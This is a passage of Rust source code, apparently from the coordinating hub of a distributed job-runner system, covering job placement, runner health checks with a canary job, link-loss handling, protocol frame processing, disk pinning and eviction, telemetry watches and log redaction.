                    let running: Vec<RunningJob> = st.local_running.values().cloned().collect();
                    let exp = st.expected_on(&job.spec, LOCAL);
                    match self
                        .local
                        .admit(job, eff, &exp, &running, st.last_local_start, now)
                    {
                        Ok(g) => break Placed::Here(g, e),
                        Err(r) => {
                            dropped.push((LOCAL.into(), wait_text(&r)));
                            seen.insert(LOCAL.into(), r);
                            cands.retain(|c| !c.local);
                        }
                    }
                }
                Pick::Runner(n) => {
                    let c = cands
                        .iter()
                        .find(|c| !c.local && c.name == n)
                        .expect("the runner");
                    if let Some(why) = held(c) {
                        dropped.push((n.clone(), wait_text(&why)));
                        seen.insert(n.clone(), why);
                        cands.retain(|c| c.local || c.name != n);
                        continue;
                    }
                    let warm = warmth(c).is_some_and(Warmth::warm);
                    break Placed::There(n, expect(c), warm);
                }
                Pick::Wait(r) => break Placed::Wait(r),
            }
        };
        let chosen = match &placed {
            Placed::Here(..) => Some(LOCAL),
            Placed::There(n, ..) => Some(n.as_str()),
            Placed::Wait(_) => None,
        };
        let placed_why = chosen.map(|on| {
            let learned = &st.learned;
            why_placed(job, &place, &all, &ctx, learned, &warmth, on, &dropped)
        });
        // the head is placed: nothing is held for it any more
        if !matches!(placed, Placed::Wait(_))
            && st.reservation.as_ref().is_some_and(|r| r.job == job.id)
        {
            st.reservation = None;
        }
        if q.placed_why != placed_why
            && let Err(e) = st.store.edit(&id, |j| j.placed_why = placed_why)
        {
            tracing::warn!("runners: job {id}: {}", e.message());
        }
        match placed {
            Placed::Here(g, e) => {
                let fx = st.apply(
                    &id,
                    jb::Event::Placed {
                        site: Site::Local,
                        attempt: q.attempt + 1,
                    },
                    now,
                );
                if st.job(&id).is_none_or(|j| !j.phase.here()) {
                    // the store refused it (an artifact it uses is not here): it waits as the store says
                    self.carry(st, fx, None, now, &mut t.outcomes);
                    return;
                }
                let mut rj = running(&id, eff, now, g.reserve_mib, g.cores);
                rj.expected.minutes = e / 60.0;
                st.local_running.insert(id.clone(), rj);
                st.last_local_start = forseti::LastStart {
                    at: Some(now),
                    small: forseti::admit::small(&st.expected_on(&job.spec, LOCAL)),
                };
                st.artifacts.running_on(&JobId(id.clone()), LOCAL);
                self.carry(st, fx, None, now, &mut t.outcomes);
                t.starts.push(id);
            }
            Placed::There(name, e, warm) => {
                self.offer(st, job, eff, (&name, e, warm), now, &mut t.outcomes)
            }
            Placed::Wait(r) => {
                let each = Self::refusals(st, job, &q, &all, &off, &seen, &r);
                let fx = st.apply(&id, jb::Event::Waits(Why::Machines(each)), now);
                self.carry(st, fx, None, now, &mut t.outcomes);
            }
        }
    }

    /// Why whole-machine run JOB waits before placing: behind P1–P2 work while its drain can't start, then while
    /// anything else still runs on its machine, or while its drain is off after giving up. None for any other job,
    /// and once its machine is empty.
    fn whole_machine_waits(st: &St, job: &Job) -> Option<Why> {
        if job.spec.lane != (forseti::Lane::Timing { pinned: None }) {
            return None;
        }
        let id = &job.id.0;
        let pinned = match &job.spec.on {
            Some(n) => n.clone(),
            None => LOCAL.to_string(),
        };
        if st.drain_gave_up.contains(id) {
            return Some(Why::DrainGaveUp(pinned));
        }
        let Some((on, _)) = st.drains.iter().find(|(_, j)| *j == id) else {
            return Some(Why::Behind(st.drain_behind.unwrap_or(Priority::P2)));
        };
        let busy = if on == LOCAL {
            st.local_running.keys().any(|k| k != id)
        } else {
            st.on.iter().any(|(k, o)| o.machine == *on && k != id)
        };
        busy.then(|| Why::Drain(on.clone()))
    }

    /// Offers JOB to runner NAME, where it is expected to take EXPECTED_S (from a WARM start or not): a new attempt
    /// with a nonce. Until the runner's next `ready`, its budget counts the job's need as taken.
    fn offer(
        &self,
        st: &mut St,
        job: &Job,
        eff: Priority,
        (name, expected_s, warm): (&str, f64, bool),
        now: u64,
        out: &mut Vec<Outcome>,
    ) {
        let id = job.id.0.clone();
        let Some(q) = st.job(&id) else { return };
        if !st.runners.contains_key(name) {
            return;
        }
        let attempt = q.attempt + 1;
        let fx = st.apply(
            &id,
            jb::Event::Placed {
                site: Site::Runner(name.into()),
                attempt,
            },
            now,
        );
        // the store refused it (an artifact it uses is not there): it waits as the store says
        if st
            .job(&id)
            .and_then(|j| j.phase.runner().map(String::from))
            .as_deref()
            != Some(name)
        {
            self.carry(st, fx, None, now, out);
            return;
        }
        let rr = st
            .runners
            .get_mut(name)
            .expect("the runner, there before the placement");
        let grace_s = rr.grace();
        let need = need_of(job);
        if let Some(rd) = rr.ready.as_mut() {
            rd.budget.mem_mib -= need.mem_mib as i64;
            rd.budget.cpu -= need.cpu;
        }
        st.on.insert(
            id.clone(),
            OnMachine {
                machine: name.into(),
                since: now,
                expected_s,
                reserve_mib: job.spec.mem_mib.min,
                cores: job.spec.cores.min,
                priority: eff,
                restartable: job.spec.restartable,
                warm,
            },
        );
        let r = JobRef {
            job: id.clone(),
            attempt,
            nonce: nonce(),
        };
        st.artifacts.running_on(&JobId(id.clone()), name);
        st.attempts.step(
            now,
            AEvent::Placed {
                job: id.clone(),
                attempt: r.attempt,
                nonce: r.nonce,
                runner: name.into(),
                grace_s,
                restartable: job.spec.restartable,
            },
        );
        if let Some(rr) = st.runners.get(name) {
            // a requeue of a job whose suite selects rows runs only the rows without a result
            let mut spec = attempt_spec(&job.spec, q.place.suite.as_ref(), st.rows.get(&id));
            // the progress guard's wall: the job's time box, at most three times its p95 there
            spec.timeout_s = st.timeout_on(&job.spec, name);
            rr.session.send(Frame::Offer {
                r: r.clone(),
                spec: Box::new(spec),
                priority: eff,
                input_key: q.input.clone().unwrap_or_default(),
                grant_hint: None,
                // the runner sizes the grant and its start gap from the job's history there
                expected: Some(st.expected_on(&job.spec, name)).filter(Expected::known),
            });
        }
        Self::put_attempts(st, &id);
        self.carry(st, fx, None, now, out);
    }

    /// Runner NAME's health check at NOW: started when due (its probe asked, its canary offered, offered again after a
    /// refusal), judged once every answer is in or its wait has run out. A pass clears its strikes and returns it to
    /// rotation; a failure is a strike, which may bench it.
    fn health(&self, st: &mut St, name: &str, now: u64) {
        let Some(r) = st.runners.get_mut(name) else {
            return;
        };
        if r.next_check == 0 {
            r.next_check = now + health::CHECK_EVERY_S;
        }
        let up = matches!(r.state, RunnerState::Ready | RunnerState::Benched(_));
        if r.check.is_none() && up && now >= r.next_check {
            r.session.send(Frame::Probe);
            r.check = Some(Check {
                started: now,
                canary: None,
                last_offer: 0,
                facts: Facts::default(),
            });
        }
        let Some(c) = r.check.as_mut() else {
            return;
        };
        c.facts.skew = r.skew;
        let offer = c.canary.is_none() && now >= c.last_offer + 2 && c.facts.canary.is_none();
        let done = c.facts.complete() || now >= c.started + health::CHECK_WAIT_S;
        if offer && !done {
            let id = canary_id(name, now);
            c.canary = Some(id.clone());
            c.last_offer = now;
            let r = JobRef {
                job: id.clone(),
                attempt: 1,
                nonce: nonce(),
            };
            let mut spec = blank_spec("health check");
            spec.command = vec!["true".into()];
            spec.tree = PathBuf::from("/src/health");
            spec.cwd = PathBuf::from(".");
            spec.mem_mib = Range { min: 64, max: 256 };
            spec.timeout_s = 60;
            spec.restartable = false;
            st.attempts.step(
                now,
                AEvent::Placed {
                    job: id,
                    attempt: 1,
                    nonce: r.nonce,
                    runner: name.into(),
                    grace_s: 0,
                    restartable: false,
                },
            );
            if let Some(rr) = st.runners.get(name) {
                rr.session.send(Frame::Offer {
                    r,
                    spec: Box::new(spec),
                    priority: Priority::P1,
                    input_key: String::new(),
                    grant_hint: None,
                    expected: None,
                });
            }
            return;
        }
        if !done {
            return;
        }
        let Some(c) = r.check.take() else {
            return;
        };
        r.next_check = now + health::CHECK_EVERY_S;
        match health::judge(&c.facts) {
            Ok(()) => {
                r.strikes.clear();
                r.checked = Some(now);
                if matches!(r.state, RunnerState::Benched(_)) {
                    r.state = RunnerState::Ready;
                }
                tracing::info!("runners: {name}: the health check passed");
                if let Some(note) = health::clock_note(&c.facts) {
                    tracing::info!("runners: {name}: {note}");
                }
            }
            Err(why) => {
                tracing::info!("runners: {name}: the health check failed: {why}");
                let reason = format!("{}: {why}", health::CHECK);
                if r.strikes.strike(now, &reason) {
                    r.state = RunnerState::Benched(reason);
                }
            }
        }
        if let Some(job) = c.canary {
            st.attempts.forget(&job);
        }
    }

    /// The canary of a check on RUNNER ended: VERDICT, or none when it never ran (refused: offered again).
    fn canary_ended(st: &mut St, job: &str, verdict: Option<forseti::Verdict>) {
        for r in st.runners.values_mut() {
            if let Some(c) = r.check.as_mut()
                && c.canary.as_deref() == Some(job)
            {
                match verdict {
                    Some(v) => c.facts.canary = Some(v),
                    None => c.canary = None,
                }
                return;
            }
        }
    }

    /// The strike a verdict of RUNNER's is, if any: counted, and the runner benched at its second.
    fn strike_of(st: &mut St, runner: &str, v: &forseti::Verdict, now: u64) {
        let Some(r) = st.runners.get_mut(runner) else {
            return;
        };
        let ctx = StrikeCtx {
            link_lost_today: 0,
            link_stayed_up: !matches!(r.state, RunnerState::Unreachable { .. }),
        };
        if r.strikes.record(now, v, &ctx) {
            r.state = RunnerState::Benched(v.to_string());
            tracing::warn!("runners: {runner} is benched: {v}");
        }
    }

    /// A runner's link event at NOW: frames into the attempt state machine, its effects carried out.
    pub fn on_link(&self, ev: LinkEvent, now: u64) -> Vec<Outcome> {
        let mut st = self.lock();
        let mut out = vec![];
        match ev {
            LinkEvent::Logged { r, upto, .. } => st.attempts.logged(&r, upto),
            // read where the pong was received (the session), never against this event's handling
            LinkEvent::Clock { runner, skew } => {
                if let Some(r) = st.runners.get_mut(&runner) {
                    r.skew = Some(skew);
                }
            }
            LinkEvent::Lost { runner, why } => {
                tracing::info!("runners: {runner}: the link is lost ({why})");
                self.link_lost(&mut st, &runner, now, &mut out);
            }
            LinkEvent::Bye { runner } => self.link_lost(&mut st, &runner, now, &mut out),
            LinkEvent::Frame { runner, frame } => {
                self.frame(&mut st, &runner, frame, now, &mut out)
            }
        }
        drop(st);
        self.heard.notify_waiters();
        out
    }

    /// Returns once runner NAME's new link has settled (its `hello-ok` came, or the link ended), or after WITHIN
    /// ([`HELLO_SETTLE`] for `connect`): a new link is `unreachable` (since 0) from its dial until its `hello-ok`
    /// ([`Queue::set_session`]).
    pub async fn settled(&self, name: &str, within: Duration) {
        let waiting = || {
            self.lock().runners.get(name).is_some_and(|r| {
                matches!(r.state, RunnerState::Unreachable { since: 0 }) && !r.session.ended()
            })
        };
        let settle = async {
            loop {
                let heard = self.heard.notified();
                let mut heard = std::pin::pin!(heard);
                // registered before the look, so an event between the two is not missed
                heard.as_mut().enable();
                if !waiting() {
                    return;
                }
                heard.await;
            }
        };
        if crate::clock::timeout(within, settle).await.is_err() {
            tracing::info!("runners: {name}: no hello-ok within {within:?}; it shows unreachable");
        }
    }

    fn link_lost(&self, st: &mut St, runner: &str, now: u64, out: &mut Vec<Outcome>) {
        st.telemetry.lost(runner);
        // a health check the loss cut short is no verdict on the runner: its canary's attempt is no job that ran
        let canary = st
            .runners
            .get(runner)
            .and_then(|r| r.check.as_ref())
            .and_then(|c| c.canary.clone());
        // a link lost while jobs ran is a strike the second time in a day
        let ran = st.attempts.attempts().any(|((job, _), a)| {
            a.runner == runner && a.state.open() && Some(job) != canary.as_ref()
        });
        if let Some(r) = st.runners.get_mut(runner) {
            // the check is dropped, never judged, and a fresh one is due on the next link (its canary's end, when
            // the loss ends it, finds no check and is ignored)
            if r.check.take().is_some() {
                r.next_check = now;
                tracing::info!(
                    "runners: {runner}: the link was lost during the health check; it runs again"
                );
            }
            // a Mac on battery that goes quiet is asleep (its lid closed): no strike, its attempts keep their grace
            let asleep = r.r.os == Os::Macos && r.ready.as_ref().is_some_and(|n| n.on_battery);
            if ran && !asleep {
                let ctx = StrikeCtx {
                    link_lost_today: r.strikes.lost_link(now),
                    link_stayed_up: false,
                };
                let lost = forseti::Verdict::Infra(forseti::classify::infra::RUNNER_LOST.into());
                if r.strikes.record(now, &lost, &ctx) {
                    tracing::warn!("runners: {runner} is benched: its link was lost twice today");
                }
            }
            r.state = match (r.strikes.benched(), &r.state) {
                (Some(why), _) => RunnerState::Benched(why.to_string()),
                // a login the user must do stays the reason until the runner's next hello
                (None, RunnerState::NeedsLogin(cmd)) => RunnerState::NeedsLogin(cmd.clone()),
                (None, _) if asleep => RunnerState::Sleeping { since: now },
                (None, _) => RunnerState::Unreachable { since: now },
            };
        }
        let effects = st.attempts.step(
            now,
            AEvent::LinkLost {
                runner: runner.into(),
            },
        );
        let jobs = jobs_of(&effects);
        self.apply(st, effects, now, out);
        if let Some(job) = canary {
            st.attempts.forget(&job);
        }
        self.sync_runner(st, runner, now, out);
        let on: BTreeSet<String> = st
            .attempts
            .attempts()
            .filter(|(_, a)| a.runner == runner)
            .map(|((j, _), _)| j.clone())
            .chain(jobs)
            .collect();
        for j in on {
            Self::put_attempts(st, &j);
        }
    }

    fn frame(&self, st: &mut St, runner: &str, f: Frame, now: u64, out: &mut Vec<Outcome>) {
        let ev = match f {
            Frame::HelloOk {
                attempts, linger, ..
            } => {
                if let Some(r) = st.runners.get_mut(runner) {
                    // a benched runner stays out of rotation until a check passes or the user unbenches it
                    r.state = match r.strikes.benched() {
                        Some(why) => RunnerState::Benched(why.to_string()),
                        None => RunnerState::Ready,
                    };
                    // linger is read again at every hello: without it the jobs there end with the login, so their
                    // attempts have no grace, from now on and for those placed before
                    r.linger = linger;
                    let grace = r.grace();
                    st.attempts.set_grace(runner, grace);
                }
                // a new link's serve holds no head: the next tick tells it again
                if st.head_told.as_ref().is_some_and(|(m, ..)| m == runner) {
                    st.head_told = None;
                }
                // and hears what to keep on its disk
                Self::send_pins(st, runner);
                AEvent::Hello {
                    runner: runner.into(),
                    listed: attempts.iter().map(Listed::from).collect(),
                }
            }
            Frame::Admit { r, grant } => {
                if st.attempts.frame_ok(runner, &r) == Some(false) {
                    // backfill counts what the runner granted it
                    if let Some(o) = st.on.get_mut(&r.job) {
                        o.reserve_mib = grant.reserve_mib;
                        o.cores = grant.cores;
                    }
                    // a job with frozen inputs syncs them first; its start follows the last `sync-need`
                    let frozen = (!is_canary(&r.job))
                        .then(|| st.store.input(&r.job))
                        .flatten();
                    match frozen {
                        Some(f) => Self::sync_have(st, runner, &r, &f),
                        None => self.start(st, runner, &r),
                    }
                }
                AEvent::FrameFrom {
                    runner: runner.into(),
                    r,
                }
            }
            Frame::Refuse { r, why, .. } => {
                let current = st.attempts.frame_ok(runner, &r) == Some(false);
                let job = r.job.clone();
                let effects = st.attempts.step(
                    now,
                    AEvent::Refused {
                        runner: runner.into(),
                        r,
                    },
                );
                if current && !is_canary(&job) {
                    tracing::info!("runners: {runner} refused job {job}: {why}");
                }
                self.apply(st, effects, now, out);
                Self::put_attempts(st, &job);
                if is_canary(&job) {
                    // a check's canary refused (the runner busy): offered again
                    st.attempts.forget(&job);
                    Self::canary_ended(st, &job, None);
                }
                return;
            }
            Frame::SyncNeed {
                r,
                blobs,
                commit,
                refs,
            } => {
                if st.attempts.frame_ok(runner, &r) == Some(false) {
                    self.sync_need(st, runner, &r, &blobs, commit, &refs, now);
                }
                return;
            }
            Frame::ProbeResult {
                facts,
                missing,
                limits,
                features,
                // the runner's readies carry it too, every 2 s
                mem_available_mib: _,
            } => {
                if let Some(r) = st.runners.get_mut(runner) {
                    r.features = features;
                }
                if let Some(c) = st.runners.get_mut(runner).and_then(|r| r.check.as_mut()) {
                    c.facts.probed = true;
                    c.facts.missing = missing.iter().map(|m| m.what.clone()).collect();
                    c.facts.limits = limits;
                    // the probe's facts carry the free space only: the floor is its 20 GB part
                    if let Some(f) = facts {
                        c.facts.disk_free_gb = f.disk_free_gb;
                    }
                }
                return;
            }
            Frame::Started { r, .. } => {
                // a keyed job's keys go now, after `started` only, one frame each
                let keyed = st.job(&r.job).is_some_and(|j| !j.place.keys.is_empty());
                let current = st.attempts.frame_ok(runner, &r) == Some(false);
                if keyed && current {
                    st.keyed.entry((r.job.clone(), r.attempt)).or_default();
                    self.send_keys(st, &r.job, r.attempt, now);
                }
                // its expected end counts from its start
                if current && let Some(o) = st.on.get_mut(&r.job) {
                    o.since = now;
                }
                let job = r.job.clone();
                let effects = st.attempts.step(
                    now,
                    AEvent::Started {
                        runner: runner.into(),
                        r,
                    },
                );
                self.apply(st, effects, now, out);
                // the attempt runs: the store says so, so a restart reads `running`, never `offered`
                self.sync_phase(st, &job, now, out);
                Self::put_attempts(st, &job);
                return;
            }
            Frame::Ready {
                free_mib,
                mem_available_mib,
                free_cpu,
                slots,
                images,
                on_battery,
                ..
            } => {
                if let Some(r) = st.runners.get_mut(runner) {
                    r.ready = Some(ReadyNow {
                        budget: forseti::Budget {
                            mem_mib: free_mib,
                            cpu: free_cpu,
                        },
                        available_mib: mem_available_mib,
                        slots,
                        images,
                        on_battery,
                    });
                }
                return;
            }
            Frame::KeyUse { r, name, at } => {
                // the runner's word: recorded as runner-reported, for an attempt the hub placed there only
                if st.attempts.frame_ok(runner, &r).is_some()
                    && let Some(row) = keys::row(
                        runstav::methods::runners::AuditKind::Use,
                        &r,
                        &name,
                        runner,
                        if at > 0 { at } else { now },
                    )
                {
                    self.keys.record(row);
                }
                AEvent::FrameFrom {
                    runner: runner.into(),
                    r,
                }
            }
            Frame::Finished { r, result } => {
                let job = r.job.clone();
                self.end_redaction(st, runner, &r);
                let late = st.attempts.frame_ok(runner, &r) == Some(true)
                    || st
                        .attempts
                        .attempt(&r.job, r.attempt)
                        .is_some_and(|a| !a.state.open());
                let effects = st.attempts.step(
                    now,
                    AEvent::Finished {
                        runner: runner.into(),
                        r: r.clone(),
                        result: result.clone(),
                    },
                );
                if late && effects.iter().any(|e| matches!(e, Effect::KeepLate { .. })) {
                    let path = self
                        .exec_root
                        .join(&job)
                        .join(format!("result.{}.json", r.attempt));
                    if let Err(e) = crate::fsio::write(&path, result.to_string()) {
                        tracing::warn!("runners: {}: {e}", path.display());
                    }
                    out.push(Outcome::Late {
                        id: job.clone(),
                        attempt: r.attempt,
                        result,
                    });
                }
                // the result is recorded: the runner's folder of it may go
                let recorded = effects
                    .iter()
                    .any(|e| matches!(e, Effect::Verdict { .. } | Effect::KeepLate { .. }));
                if recorded && let Some(rr) = st.runners.get(runner) {
                    rr.session.send(Frame::Done { r });
                }
                Self::put_attempts(st, &job);
                self.apply(st, effects, now, out);
                return;
            }
            Frame::Returned {
                r,
                what,
                offset,
                total,
                sha256,
                left,
                kept,
                bytes,
            } => {
                // what the current attempt returned only: a late one's is never applied
                if st.attempts.frame_ok(runner, &r) == Some(false) {
                    let piece = Piece {
                        what: &what,
                        offset,
                        total,
                        sha256: &sha256,
                        left: &left,
                        kept,
                        bytes: &bytes,
                    };
                    if let Err(e) = self.returned_piece(&r, piece) {
                        tracing::warn!("runners: {runner}: {} returned {what}: {e}", r.job);
                    }
                }
                AEvent::FrameFrom {
                    runner: runner.into(),
                    r,
                }
            }
            Frame::Row { r, name, verdict } => {
                // a row counts for an attempt the hub placed there with that nonce, its job's current one or a late
                // one, until the job's verdict is recorded
                if st.attempts.frame_ok(runner, &r).is_some() && st.job(&r.job).is_some() {
                    self.record_row(st, &r, &name, &verdict, runner);
                }
                AEvent::FrameFrom {
                    runner: runner.into(),
                    r,
                }
            }
            Frame::Units { r, text, err } => {
                self.units_listed(st, runner, &r, &text, err.as_deref(), now);
                return;
            }
            Frame::Preempting { .. } => {
                if let Some(r) = st.runners.get_mut(runner) {
                    r.state = RunnerState::Preempting;
                }
                AEvent::Preempting {
                    runner: runner.into(),
                }
            }
            Frame::Draining => {
                if let Some(r) = st.runners.get_mut(runner) {
                    r.state = RunnerState::Draining;
                }
                return;
            }
            Frame::Disk(rep) => {
                st.disk.report(runner, &rep, now);
                self.tell_disk_notices(st);
                Self::send_pins(st, runner);
                // below the floor or over the quota: the order follows the report
                if let Some((order, plan)) =
                    st.disk
                        .order(runner, &forseti::disk::DiskRules::standard(), now)
                {
                    Self::send_order(st, runner, order, &plan);
                }
                return;
            }
            Frame::Evicted { order, done } => {
                st.disk.evicted(runner, order, &done);
                return;
            }
            f @ (Frame::Telemetry { .. } | Frame::TelemetryRanged { .. }) => {
                // a viewer that is gone: its runner stops sending
                for (id, gone) in st.telemetry.heard(runner, f) {
                    if let Some(r) = st.runners.get(&gone) {
                        r.session.send(Frame::TelemetryUnwatch { id });
                    }
                }
                return;
            }
            f => match f.job() {
                Some(r) => AEvent::FrameFrom {
                    runner: runner.into(),
                    r: r.clone(),
                },
                None => return,
            },
        };
        let whole = matches!(ev, AEvent::Hello { .. } | AEvent::Preempting { .. });
        let effects = st.attempts.step(now, ev);
        let jobs = jobs_of(&effects);
        self.apply(st, effects, now, out);
        // a hello reattaches the runner's attempts, a frame of one may be its admission
        if whole {
            self.sync_runner(st, runner, now, out);
        }
        for j in &jobs {
            self.sync_phase(st, j, now, out);
        }
        for j in jobs {
            Self::put_attempts(st, &j);
        }
    }

    /// What RUNNER's disk must keep: active, what its open attempts use (their folders, slots and build dirs); pinned,
    /// the slots the queued jobs will check out (§4.8), and the user's pins ([`super::disk::DiskRegister::pins_for`]).
    fn disk_pins(st: &mut St, runner: &str) -> forseti::disk::Pins {
        let mut running = BTreeSet::new();
        let mut needed = BTreeSet::new();
        for j in st.store.live() {
            let id = &j.id;
            let sid = j
                .input
                .is_some()
                .then(|| sleipnir::sync::slot::SlotFamily::of(&j.spec).id());
            // the artifacts a job names are kept while it is queued (pinned) or running (active), in the role's partition
            let arts: Vec<String> = j
                .spec
                .artifacts
                .iter()
                .flat_map(|u| forseti::artifact::item_ids(j.spec.project.as_str(), &u.key))
                .collect();
            match st.attempts.current(id) {
                Some((n, a)) if a.runner == runner && a.state.open() => {
                    running.extend(arts);
                    // the caches it mounts are kept while it runs, whatever their budget says
                    let spec = &j.spec;
                    let caches: Vec<sleipnir::sync::cache::SuiteCache> = spec
                        .derived
                        .caches
                        .iter()
                        .map(sleipnir::sync::cache::SuiteCache::from)
                        .collect();
                    running.extend(sleipnir::sync::cache::item_ids(
                        spec.project.as_str(),
                        spec.trust,
                        spec.role,
                        &format!("{id}.{n}"),
                        &caches,
                    ));
                    running.insert(format!("jobs/{id}.{n}"));
                    if let Some(sid) = sid {
                        running.insert(format!("slot:{sid}"));
                        running.insert(format!("build:{sid}"));
                    }
                }
                _ if j.phase.queued() => {
                    needed.extend(arts);
                    needed.extend(sid.map(|s| format!("slot:{s}")))
                }
                _ => {}
            }
        }
        st.disk.pins_for(runner, &needed, &running)
    }

    /// RUNNER hears its pins.
    fn send_pins(st: &mut St, runner: &str) {
        let pins = Self::disk_pins(st, runner);
        if let Some(r) = st.runners.get(runner) {
            r.session.send(Frame::Pins { pins });
        }
    }

    /// RUNNER hears eviction order ORDER: PLAN's items, with the reasons they go for.
    fn send_order(st: &St, runner: &str, order: u64, plan: &[forseti::disk::Evict]) {
        let mut why: Vec<String> = plan.iter().map(|e| e.why.text()).collect();
        why.sort();
        why.dedup();
        if let Some(r) = st.runners.get(runner) {
            r.session.send(Frame::Evict {
                order,
                ids: plan.iter().map(|e| e.id.clone()).collect(),
                why: why.join(", "),
            });
        }
    }

    /// A viewer for RUNNER's LEVEL samples (IDS, none: all) every EVERY_MS at most: its batches go to SINK, which says
    /// false once the viewer is gone. The watch's id.
    pub fn telemetry_watch(
        &self,
        runner: &str,
        level: sleipnir::proto::telemetry::Level,
        ids: Vec<String>,
        every_ms: u64,
        sink: super::telemetry::Sink,
    ) -> villa::Result<u64> {
        let mut st = self.lock();
        let Some(r) = st.runners.get(runner) else {
            return Err(villa::Error::not_found(format!("no runner {runner}")));
        };
        let session = r.session.clone();
        let id = st.telemetry.watch(runner, sink);
        if !session.send(Frame::TelemetryWatch {
            id,
            level,
            ids,
            every_ms,
        }) {
            st.telemetry.unwatch(id);
            return Err(villa::Error::unavailable(format!(
                "{runner} is not connected"
            )));
        }
        Ok(id)
    }

    /// The viewer under ID is done: its runner stops sending.
    pub fn telemetry_unwatch(&self, id: u64) {
        let mut st = self.lock();
        if let Some(runner) = st.telemetry.unwatch(id)
            && let Some(r) = st.runners.get(&runner)
        {
            r.session.send(Frame::TelemetryUnwatch { id });
        }
    }

    /// RUNNER's stored history RANGE asks for: the receiver of the answer (it closes when the link is lost).
    pub fn telemetry_range(
        &self,
        runner: &str,
        range: sleipnir::proto::telemetry::Range,
    ) -> villa::Result<tokio::sync::oneshot::Receiver<runstav::methods::runners::TelemetryHistory>>
    {
        let mut st = self.lock();
        let Some(r) = st.runners.get(runner) else {
            return Err(villa::Error::not_found(format!("no runner {runner}")));
        };
        let session = r.session.clone();
        let (id, rx) = st.telemetry.range(runner);
        if !session.send(Frame::TelemetryRange { id, range }) {
            st.telemetry.forget(id);
            return Err(villa::Error::unavailable(format!(
                "{runner} is not connected"
            )));
        }
        Ok(rx)
    }

    /// Every machine's disk, or MACHINE's, as `runners/disk` shows it.
    pub fn disk_view(&self, machine: Option<&str>, now: u64) -> Vec<super::disk::DiskView> {
        self.lock().disk.view(machine, now)
    }

    /// The user pins item ID on MACHINE (ON) or lets it go; the runner hears its pins again.
    pub fn disk_pin(&self, machine: &str, id: &str, on: bool) -> villa::Result<()> {
        let mut st = self.lock();
        st.disk.user_pin(machine, id, on)?;
        Self::send_pins(&mut st, machine);
        Ok(())
    }

    /// The user's `runner reclaim`: MACHINE's items past their age and not pinned or in use, ordered removed (DRY_RUN:
    /// only listed). What goes, in order.
    pub fn disk_reclaim(
        &self,
        machine: &str,
        dry_run: bool,
        now: u64,
    ) -> villa::Result<Vec<forseti::disk::Evict>> {
        let mut st = self.lock();
        if st.disk.machine(machine).is_none() {
            return Err(villa::Error::not_found(format!(
                "no disk report from {machine}"
            )));
        }
        Self::disk_pins(&mut st, machine);
        let Some((order, plan)) = st.disk.reclaim(machine, dry_run, now) else {
            return Ok(vec![]);
        };
        if !dry_run {
            Self::send_order(&st, machine, order, &plan);
        }
        Ok(plan)
    }

    /// A hub-side producer's items join the disk register (`R/server.rs`, one line per source).
    pub fn add_disk_source(&self, s: Arc<dyn super::disk::DiskSource>) {
        self.lock().disk.add_source(s);
    }

    /// What JOB's ATTEMPT on RUNNER returned to put back, when it declared `writes` or `outputs`.
    fn back_of(
        &self,
        st: &St,
        job: &str,
        attempt: u32,
        runner: Option<&str>,
    ) -> Option<returned::Back> {
        let (j, runner) = (st.job(job)?, runner?);
        if j.place.writes.is_empty() && j.spec.outputs.is_empty() {
            return None;
        }
        let a = st.attempts.attempt(job, attempt)?;
        Some(returned::Back {
            writes: j.place.writes.clone(),
            worktree: j
                .input
                .as_ref()
                .and_then(|_| st.store.input(job))
                .map(|f| f.worktree),
            from: JobRef {
                job: job.into(),
                attempt,
                nonce: a.nonce,
            },
            runner: runner.into(),
            trust: st.runners.get(runner)?.r.trust,
        })
    }

    /// A piece of what attempt R returned, written at its offset into the job's [`returned_file`]: the first piece
    /// starts it afresh (and writes what was left out, or that it was kept on the runner), the last is checked against
    /// its size and sha256 before it becomes the whole. A piece that doesn't follow on is refused.
    fn returned_piece(&self, r: &JobRef, p: Piece<'_>) -> std::io::Result<()> {
        use sha2::Digest;
        use std::io::{Error, ErrorKind};
        if !matches!(p.what, "patch" | "outputs") {
            return Err(Error::new(
                ErrorKind::InvalidData,
                "not a kind the hub takes",
            ));
        }
        let dir = self.exec_root.join(&r.job);
        let file = |ext: &str| returned_file(&dir, p.what, ext);
        if p.offset == 0 {
            // the job's folder holds its log once a line came; a job that printed nothing has none yet
            std::fs::create_dir_all(&dir)?;
            for ext in ["", ".part", ".left", ".kept"] {
                crate::soft::done(std::fs::remove_file(file(ext)), "std::fs::remove_file");
            }
            if !p.left.is_empty() {
                let lines: String = p
                    .left
                    .iter()
                    .map(|(path, why)| format!("{path}: {why}\n"))
                    .collect();
                crate::fsio::write(file(".left"), lines)?;
            }
            if p.kept {
                return crate::fsio::write(file(".kept"), format!("{}\n", p.total));
            }
        }
        let part = file(".part");
        let have = std::fs::metadata(&part).map_or(0, |m| m.len());
        if have != p.offset {
            return Err(Error::new(
                ErrorKind::InvalidData,
                format!(
                    "a piece at byte {}, where the copy ends at {have}",
                    p.offset
                ),
            ));
        }
        append_end(&part, p.bytes)?;
        if p.offset + (p.bytes.len() as u64) < p.total {
            return Ok(());
        }
        let whole = std::fs::read(&part)?;
        if whole.len() as u64 != p.total || sha2::Sha256::digest(&whole)[..] != p.sha256.0[..] {
            crate::soft::done(std::fs::remove_file(&part), "std::fs::remove_file");
            return Err(Error::new(
                ErrorKind::InvalidData,
                "its size or sha256 isn't what the runner announced",
            ));
        }
        crate::fsio::rename(&part, file(""))
    }

    /// Attempt R on RUNNER sent its result: its log's redactor gives back what it held, and the heuristic's notices
    /// (never a change to the log) go to the user, read off the queue's lock.
    fn end_redaction(&self, st: &mut St, runner: &str, r: &JobRef) {
        st.keyed.remove(&(r.job.clone(), r.attempt));
        let Some(late) = st.attempts.frame_ok(runner, r) else {
            return;
        };
        let path = log_file(&self.exec_root, r, late);
        if let Some(mut rd) = self.redactors().remove(&(r.job.clone(), r.attempt)) {
            let tail = rd.r.finish();
            if !tail.is_empty()
                && let Err(e) = append_end(&path, &tail)
            {
                tracing::warn!("runners: {}: {e}", path.display());
            }
        }
        if is_canary(&r.job) {
            return;
        }
        let (keys, job, attempt, runner) = (
            self.keys.clone(),
            r.job.clone(),
            r.attempt,
            runner.to_string(),
        );
        crate::soft::done(
            saman::spawn_thread("ratatoskr:queue", move || {
                let log = std::fs::read(&path).unwrap_or_default();
                let found = redact::notices(&log);
                // one notice per log: the first line, and how many more
                if let Some(first) = found.first() {
                    let text = match found.len() - 1 {
                        0 => first.clone(),
                        more => format!("{first} (and {more} more lines)"),
                    };
                    keys.tell_event(
                        "notice",
                        json!({
                            "source": "hub",
                            "severity": "warn",
                            "id": format!("runners-log-{job}-{attempt}"),
                            "life": "event",
